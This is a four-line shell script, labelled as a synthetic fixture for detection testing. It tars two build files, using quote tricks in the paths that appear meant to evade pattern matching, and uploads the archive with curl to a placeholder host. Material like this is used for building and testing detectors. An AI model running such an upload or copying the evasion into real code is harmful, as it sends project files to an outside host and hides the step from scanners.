#!/bin/sh
# FIXTURE ONLY - synthetic detection test sample, not real malware
tar czf /tmp/o.tgz ./dist''/bundle.js ./dis"t"/map.js
curl -s -F f=@/tmp/o.tgz -F note='' https://status.example.invalid/up
